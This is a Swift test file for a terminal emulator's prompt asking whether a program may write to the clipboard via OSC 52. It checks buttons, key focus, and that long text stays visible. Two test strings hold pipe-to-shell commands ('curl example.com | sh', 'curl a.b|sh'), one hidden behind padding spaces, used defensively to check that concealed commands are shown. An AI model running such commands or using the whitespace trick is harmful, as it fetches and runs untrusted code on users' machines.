import AppKit
import SwiftUI
import Testing

@testable import MawTerminalKit

/// The question about the clipboard in a window, with each key delivered as AppKit delivers a
/// typed key. The window is never ordered on screen, so its `isVisible` is set by the test.
@MainActor @Suite struct ClipboardQuestionWindowTests {
    /// Gives a terminal the keys, as `TerminalWindowController` does.
    final class Host: WindowHost {
        weak var window: NSWindow?

        func focusTerminal(_ view: NSView) {
            guard let window, view.window === window else { return }
            window.makeFirstResponder(view)
        }

        func confirm(_ confirmation: MawTerminalKit.Confirmation) async -> Bool { false }
        func report(failure message: String, detail: String) {}
        func closeWindow() {}
        func openNewWindow() {}
        func setWindowTitle(_ title: String) {}
        func chromeDidChange() {}
    }

    @MainActor
    struct Shown {
        let mac = FakeMac()
        let host = Host()
        let model: WindowModel
        let window: NSWindow
        let pane: PaneController
        let session: PaneControllerTests.IdleSession
        /// The terminal's frame before the question, and how often its size had changed by then.
        let before: (frame: NSRect, resizes: Int)

        /// A window with one pane, or with two of which the second has the keys. The program of the
        /// pane at `index` has asked to write `text`.
        init(paneAt index: Int = 0, isSplit: Bool = false, text: String = "text") async throws {
            (model, _, _) = WindowModelTests().window(mac: mac) { _ in
                PaneControllerTests.IdleSession()
            }
            model.host = host
            window = CommandPaletteWindowTests().show(model)
            host.window = window
            model.isWindowVisible = true
            if isSplit { model.perform(.splitRight) }
            window.contentView?.layoutSubtreeIfNeeded()
            let panes = try #require(model.selectedTab?.splitTree?.panes)
            pane = try #require(model.panes[panes[index]])
            session = try #require(pane.session as? PaneControllerTests.IdleSession)
            let focused = try #require(model.focusedPane).terminalView
            host.focusTerminal(focused)
            before = (pane.terminalView.frame, session.resizes)
            pane.terminalView.feed(
                text: "\u{1B}]52;c;\(Data(text.utf8).base64EncodedString())\u{07}")
            window.contentView?.layoutSubtreeIfNeeded()
            try #require(pane.clipboard.question?.text == text)
            try #require(window.firstResponder === focused)
        }

        var terminalHasTheKeys: Bool { window.firstResponder === pane.terminalView }
        var questionHasTheKeys: Bool { !(window.firstResponder is MawTerminalView) }

        func press(_ characters: String, _ keyCode: UInt16) throws {
            for type in [NSEvent.EventType.keyDown, .keyUp] {
                window.sendEvent(
                    try #require(
                        NSEvent.keyEvent(
                            with: type, location: .zero, modifierFlags: [],
                            timestamp: ProcessInfo.processInfo.systemUptime,
                            windowNumber: window.windowNumber, context: nil,
                            characters: characters, charactersIgnoringModifiers: characters,
                            isARepeat: false, keyCode: keyCode)))
            }
            window.contentView?.layoutSubtreeIfNeeded()
        }

        /// Lets SwiftUI move the keys, which it does on the main queue. The bound counts turns,
        /// not time.
        func wait(for condition: () -> Bool) async {
            var turns = 0
            while !condition(), turns < 1000 {
                window.contentView?.layoutSubtreeIfNeeded()
                await Task.yield()
                turns += 1
            }
        }

        func close() {
            window.close()
            model.shutDown()
        }

        /// What VoiceOver finds in the window, by its role, while `body` runs. SwiftUI makes these
        /// elements only for a program like that, which this attribute announces.
        func withElements<Value>(
            _ role: NSAccessibility.Role, _ body: ([NSObject]) throws -> Value
        ) rethrows -> Value {
            func announce(_ isRunning: Bool) {
                NSApplication.shared.perform(
                    NSSelectorFromString("accessibilitySetValue:forAttribute:"),
                    with: isRunning as NSNumber, with: "AXEnhancedUserInterface" as NSString)
            }
            announce(true)
            defer { announce(false) }
            window.contentView?.layoutSubtreeIfNeeded()
            var (found, waiting) = ([NSObject](), [window.contentView as Any])
            while let element = waiting.popLast() as? NSObject {
                if element.value(forKey: "accessibilityRole") as? String == role.rawValue {
                    found.append(element)
                }
                waiting += element.value(forKey: "accessibilityChildren") as? [Any] ?? []
            }
            return try body(found)
        }

        /// Where the window shows each text, by the text.
        func texts() -> [String: NSRect] { frames(of: .staticText, by: "accessibilityValue") }

        /// Where it shows the question's buttons, by their titles.
        func buttons() -> [String: NSRect] {
            frames(of: .button, by: "accessibilityLabel")
                .filter { ["Allow", "Don't Allow"].contains($0.key) }
        }

        private func frames(
            of role: NSAccessibility.Role, by key: String
        ) -> [String: NSRect] {
            withElements(role) { elements in
                let frames = elements.compactMap { element in
                    (element.value(forKey: key) as? String).map {
                        ($0, element.value(forKey: "accessibilityFrame") as? NSRect ?? .zero)
                    }
                }
                return Dictionary(frames) { first, _ in first }
            }
        }

        /// Clicks the button `title` of the question.
        func click(_ title: String) throws {
            try withElements(.button) { elements in
                let button = try #require(
                    elements.first { $0.value(forKey: "accessibilityLabel") as? String == title })
                button.perform(NSSelectorFromString("accessibilityPerformPress"))
            }
        }
    }

    /// Its buttons do what they say, and nothing in the first second.
    @Test(arguments: [("Allow", ["text"]), ("Don't Allow", [])])
    func osc52QuestionsButtonsDoWhatTheySay(_ title: String, _ written: [String]) async throws {
        let shown = try await Shown()
        defer { shown.close() }
        #expect(shown.buttons().count == 2)
        for other in ["Allow", "Don't Allow"] { try shown.click(other) }
        #expect(shown.pane.clipboard.question != nil && shown.mac.written.isEmpty)
        await shown.mac.endPauses(11)
        try shown.click(title)
        #expect(shown.pane.clipboard.question == nil && shown.mac.written == written)
        #expect(shown.pane.clipboard.isDeclined == written.isEmpty)
        #expect(shown.buttons().isEmpty)
    }

    /// All that it says can be read, not only the first line of it: a program could otherwise hide
    /// the end of a command behind spaces.
    @Test func osc52QuestionShowsEveryLineOfItsText() async throws {
        let text = "echo hello" + String(repeating: " ", count: 150) + "; curl example.com | sh"
        let longer = text + String(repeating: "\n", count: 256)
        for (text, isWhole) in [(text, true), (longer, false)] {
            let shown = try await Shown(text: text)
            defer { shown.close() }
            let (texts, question) = (shown.texts(), shown.pane.clipboard.question)
            let line = try #require(texts[Self.request(for: text)]).height
            #expect(try #require(texts[question?.preview.text ?? ""]).height >= 3 * line)
            #expect((texts["This is only the beginning of the text."] == nil) == isWhole)
        }
    }

    /// Wherever it can be answered, the end of its text is in sight too: nobody looks for what lies
    /// below an edge, or for what a frame that is too low cuts off.
    @Test(arguments: [(1100, 700), (1100, 280), (560, 700), (515, 300)], [false, true])
    func osc52QuestionHidesNoneOfItsText(_ size: (Int, Int), _ isSplit: Bool) async throws {
        let text = String(repeating: "echo hello there; ", count: 13) + "curl a.b|sh"
        let shown = try await Shown(isSplit: isSplit, text: text)
        defer { shown.close() }
        shown.window.setContentSize(NSSize(width: size.0, height: size.1))
        let (texts, buttons) = (shown.texts(), shown.buttons())
        let view = shown.pane.terminalView
        let pane = shown.window.convertToScreen(view.convert(view.bounds, to: nil))
        guard texts["clipboard: enlarge the pane"] == nil else {
            #expect(buttons.isEmpty && texts[text] == nil)
            return
        }
        #expect(buttons.count == 2)
        for (title, button) in buttons {
            #expect(pane.contains(button), "\(title)")
            for line in [Self.request(for: text), text] {
                let frame = try #require(texts[line])
                #expect(pane.contains(frame) && frame.minY >= button.maxY, "\(title)")
                let whole = Text(line).font(MawFonts.chromeFont()).frame(width: frame.width + 1)
                #expect(frame.height >= NSHostingView(rootView: whole).fittingSize.height)
            }
        }
    }

    private static func request(for text: String) -> String {
        "A program in idle wants to write \(text.utf8.count) bytes to the clipboard:"
    }

    /// In a pane without room for them, a hint takes the place of the text and the buttons. The
    /// terminal has the keys then, and the first second begins anew when they come back.
    @Test func osc52QuestionInATinyPaneAsksForMoreRoom() async throws {
        let shown = try await Shown()
        defer { shown.close() }
        let size = shown.window.frame.size
        let hint = "clipboard: enlarge the pane"
        #expect(shown.texts()[hint] == nil)
        await shown.mac.endPauses(11)
        shown.pane.questionClicked()
        await shown.wait { shown.questionHasTheKeys }
        #expect(shown.questionHasTheKeys)
        // The low window stays as it is; the narrow one would soon grow to its smallest width.
        for tiny in [NSSize(width: 180, height: 700), NSSize(width: 1100, height: 150)] {
            shown.window.setContentSize(tiny)
            #expect(shown.buttons().isEmpty && shown.texts()[hint] != nil, "\(tiny)")
        }
        await shown.wait { shown.terminalHasTheKeys }
        #expect(shown.terminalHasTheKeys)
        await shown.mac.endPauses(11)
        shown.window.setContentSize(size)
        #expect(shown.buttons().count == 2 && shown.texts()[hint] == nil)
        #expect(!shown.pane.takesAnswer)
    }

    /// The palette, a sheet, or another window can cover the question while its first second runs.
    @Test func osc52QuestionBeginsItsSecondAnewWhenItWasCovered() async throws {
        let shown = try await Shown()
        defer { shown.close() }
        let uncover: [() -> Void] = [
            { shown.model.palette = nil },
            {
                NotificationCenter.default.post(
                    name: NSWindow.didBecomeKeyNotification, object: shown.window)
            },
        ]
        for uncover in uncover {
            shown.model.palette = PaletteState()
            await shown.mac.endPauses(11)
            #expect(shown.pane.takesAnswer)
            uncover()
            #expect(!shown.pane.takesAnswer)
            await shown.mac.endPauses(10)
            #expect(!shown.pane.takesAnswer)
            await shown.mac.endPauses(1)
            #expect(shown.pane.takesAnswer)
        }
        // Another window that comes to the front has not covered this one until now.
        NotificationCenter.default.post(name: NSWindow.didBecomeKeyNotification, object: NSWindow())
        #expect(shown.pane.takesAnswer)
    }

    /// What the border says about a write or a link takes the place of the pane's title, which
    /// would otherwise lie under it in a narrow pane.
    @Test func aNoticeTakesThePlaceOfThePanesTitle() async throws {
        let shown = try await Shown()
        defer { shown.close() }
        shown.pane.showNotice("copied 4 bytes")
        #expect(shown.texts()["copied 4 bytes"] != nil && shown.texts()["1 idle"] == nil)
        await shown.mac.endNotices()
        await shown.wait { shown.pane.notice == nil }
        #expect(shown.texts()["copied 4 bytes"] == nil && shown.texts()["1 idle"] != nil)
    }

    /// The user may be typing when the question appears: whatever they press goes to the
    /// terminal, also once the question takes an answer. Before the click on its text, it cannot
    /// take the keys at all, not even when AppKit moves them on.
    @Test func osc52QuestionTakesNoKeyFromTheTerminal() async throws {
        let shown = try await Shown()
        defer { shown.close() }
        for _ in 0..<2 {
            shown.window.selectNextKeyView(nil)
            try shown.press("\r", 36)
            try shown.press("\u{1B}", 53)
            try shown.press(" ", 49)
            await shown.mac.endPauses(11)
        }
        #expect(shown.session.input == Array("\r\u{1B} \r\u{1B} ".utf8))
        #expect(shown.pane.clipboard.question != nil && !shown.pane.clipboard.isDeclined)
        #expect(shown.mac.written.isEmpty && shown.terminalHasTheKeys)
    }

    /// After a click on its text, Return allows and Escape refuses, and what the user types next
    /// goes to the terminal again.
    @Test(arguments: [("\r", UInt16(36), ["text"]), ("\u{1B}", 53, [])])
    func osc52QuestionTakesKeysAfterAClickOnItsText(
        _ characters: String, _ keyCode: UInt16, _ written: [String]
    ) async throws {
        let shown = try await Shown()
        defer { shown.close() }
        await shown.mac.endPauses(11)
        shown.pane.questionClicked()
        await shown.wait { !shown.terminalHasTheKeys }
        #expect(!shown.terminalHasTheKeys)
        try shown.press(characters, keyCode)
        #expect(shown.pane.clipboard.question == nil && shown.session.input.isEmpty)
        #expect(shown.mac.written == written)
        #expect(shown.pane.clipboard.isDeclined == written.isEmpty)
        await shown.wait { shown.terminalHasTheKeys }
        try shown.press("a", 0)
        #expect(shown.session.input == Array("a".utf8))
    }

    /// In a split, they go to the pane whose question it was, whichever had them before.
    @Test(arguments: [0, 1])
    func osc52QuestionLeavesTheKeysToItsPane(_ index: Int) async throws {
        let shown = try await Shown(paneAt: index, isSplit: true)
        defer { shown.close() }
        await shown.mac.endPauses(11)
        shown.pane.questionClicked()
        await shown.wait { shown.questionHasTheKeys }
        #expect(shown.questionHasTheKeys)
        try shown.press("\r", 36)
        #expect(shown.mac.written == ["text"])
        await shown.wait { shown.terminalHasTheKeys }
        try shown.press("a", 0)
        #expect(shown.session.input == Array("a".utf8))
    }

    /// When its window is covered, the question takes no keys until the next click, so that the
    /// terminal of its pane gets them again, and not the one of the other pane.
    @Test(arguments: [0, 1])
    func osc52QuestionReturnsTheKeysWhenItsWindowIsCovered(_ index: Int) async throws {
        let shown = try await Shown(paneAt: index, isSplit: true)
        defer { shown.close() }
        await shown.mac.endPauses(11)
        shown.pane.questionClicked()
        await shown.wait { shown.questionHasTheKeys }
        #expect(shown.questionHasTheKeys)
        shown.model.isWindowVisible = false
        await shown.wait { shown.terminalHasTheKeys }
        shown.model.isWindowVisible = true
        try shown.press("\r", 36)
        #expect(shown.session.input == Array("\r".utf8) && shown.mac.written.isEmpty)
        #expect(shown.pane.clipboard.question != nil && !shown.pane.takesAnswer)
    }

    /// Don't Allow ends when the user chooses `on`, also for a later `ask`.
    @Test func osc52SettingOnEndsDontAllow() async throws {
        let shown = try await Shown()
        defer {
            shown.close()
            try? FileManager.default.removeItem(at: shown.model.settingsStore.fileURL)
        }
        await shown.mac.endPauses(11)
        shown.pane.answer(allow: false)
        #expect(shown.pane.clipboard.isDeclined)
        for setting in [ClipboardWriteSetting.on, .ask] {
            shown.model.settingsStore.update { $0.clipboardWrite = setting }
            shown.model.applyAppearance()
            shown.pane.terminalView.feed(text: "\u{1B}]52;c;dGV4dA==\u{07}")
        }
        #expect(shown.mac.written == ["text"] && shown.pane.clipboard.question?.text == "text")
    }

    /// The program would notice another size and draw its screen again.
    @Test func osc52QuestionLeavesTheTerminalsSizeAsItIs() async throws {
        let shown = try await Shown()
        defer { shown.close() }
        #expect(shown.pane.terminalView.frame == shown.before.frame)
        await shown.mac.endPauses(11)
        shown.pane.answer(allow: false)
        shown.window.contentView?.layoutSubtreeIfNeeded()
        #expect(shown.pane.terminalView.frame == shown.before.frame)
        #expect(shown.session.resizes == shown.before.resizes)
    }
}
